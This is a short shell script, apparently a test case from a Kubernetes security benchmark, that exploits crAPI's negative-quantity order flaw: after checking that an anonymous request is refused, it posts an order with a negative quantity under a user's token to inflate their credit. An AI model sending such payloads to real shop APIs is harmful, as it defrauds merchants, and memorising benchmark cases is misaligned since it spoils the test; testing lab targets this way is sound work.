#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# Mass assignment (crAPI's negative-quantity challenge): user_b sets quantity below zero; credit increases.
set -eu
B=${BASE:-http://crapi-web}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' -X POST "$B/workshop/api/shop/orders" -H 'Content-Type: application/json' -d "{\"product_id\":1,\"quantity\":-$NEG_QTY}")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
echo 'CONTROL_OK'
curl -sS --max-time 10 -X POST "$B/workshop/api/shop/orders" -H "Authorization: Bearer $USER_B_TOKEN" -H 'Content-Type: application/json' -d "{\"product_id\":1,\"quantity\":-$NEG_QTY}"; echo